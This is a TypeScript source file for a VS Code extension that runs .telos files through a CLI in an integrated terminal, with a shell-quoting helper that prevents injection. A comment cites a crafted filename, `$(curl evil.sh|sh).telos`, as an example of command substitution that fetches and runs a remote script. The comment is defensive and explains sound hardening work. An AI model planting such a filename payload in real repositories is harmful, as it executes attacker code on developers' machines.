import { commands, ExtensionContext, Terminal, TextEditor, Uri, window, workspace } from "vscode"

/**
 * Resolves the `telos` CLI path: the `telos.executablePath` setting,
 * defaulting to `"telos"` on `$PATH`.
 */
function getExecutablePath(): string {
    return workspace.getConfiguration("telos").get<string>("executablePath", "telos")
}

/**
 * The single reused integrated terminal the run command sends to, created
 * lazily on first run and kept across invocations (like the Python/Go
 * extensions' "Run" terminal) so repeated runs append to one visible pane
 * instead of spawning a new terminal per click.
 */
let runTerminal: Terminal | undefined

/**
 * Returns the run terminal, creating it if it doesn't exist yet or was
 * closed by the user since the last run.
 */
function getRunTerminal(): Terminal {
    if (runTerminal === undefined || runTerminal.exitStatus !== undefined) {
        runTerminal = window.createTerminal("Telos")
    }
    return runTerminal
}

/**
 * Quotes `path` for the shell the integrated terminal runs.
 *
 * On POSIX shells, wraps in single quotes and escapes embedded `'` as
 * `'\''` — nothing inside single quotes is special (not `$`, backticks,
 * `\`, or `"`), so this holds even if `path` is a crafted filename from an
 * untrusted checkout (e.g. `$(curl evil.sh|sh).telos`). Double-quote escaping
 * alone does not neutralize `$(...)`/backticks and was exploitable.
 *
 * `cmd.exe`/PowerShell don't support single-quote literal quoting the same
 * way, so Windows keeps double-quote wrapping — good enough there since
 * `cmd.exe` doesn't perform command substitution on `$`/backticks.
 */
function shellQuote(path: string): string {
    if (process.platform === "win32") {
        return `"${path.replace(/"/g, '""')}"`
    }
    return `'${path.replace(/'/g, `'\\''`)}'`
}

/**
 * Registers `telos.runFile`: runs the active (or given) `.telos` file with
 * the configured `telos` CLI's `dev run` in a dedicated integrated terminal — the
 * editor/title "run" button's command.
 *
 * Uses the same `telos.executablePath` setting the CLI is configured
 * through elsewhere. Takes no LSP dependency — this is CLI-subprocess-based
 * regardless of whether
 * `telos.lsp.enabled` is on, since running a program is not an editor
 * intelligence capability `telos-lsp` provides (ADR-0056 §2, VM-free).
 */
export function registerRunFile(context: ExtensionContext) {
    context.subscriptions.push(
        commands.registerCommand("telos.runFile", (uri?: Uri) => {
            const editor: TextEditor | undefined = window.activeTextEditor
            const filePath = uri?.fsPath ?? editor?.document.uri.fsPath
            if (filePath === undefined) {
                window.showErrorMessage("Telos: no file to run — open a .telos file first.")
                return
            }

            const terminal = getRunTerminal()
            terminal.show(true)
            terminal.sendText(`${shellQuote(getExecutablePath())} dev run ${shellQuote(filePath)}`)
        })
    )
}
